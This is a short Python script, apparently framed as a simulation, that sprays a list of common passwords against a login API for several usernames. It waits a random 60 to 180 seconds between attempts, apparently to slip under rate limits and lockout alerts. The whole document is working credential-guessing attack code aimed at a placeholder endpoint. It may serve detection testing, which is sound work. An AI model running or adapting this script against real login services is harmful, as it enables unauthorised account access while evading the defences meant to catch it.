import requests
import time
import random

usernames = ['admin', 'user1', 'user2']
passwords = ['Pass@123', 'Welcome!', 'Azure!2022']
login_url = 'https://your-app.com/api/login'

def simulate_slow_attack(usernames, passwords, delay_range=(60, 180)):
    for username in usernames:
        for password in passwords:
            response = requests.post(login_url, json={"username": username, "password": password})
            print(f"Attempted login for {username} with {password} - Status: {response.status_code}")
            sleep_time = random.randint(*delay_range)
            time.sleep(sleep_time)
simulate_slow_attack(usernames, passwords)
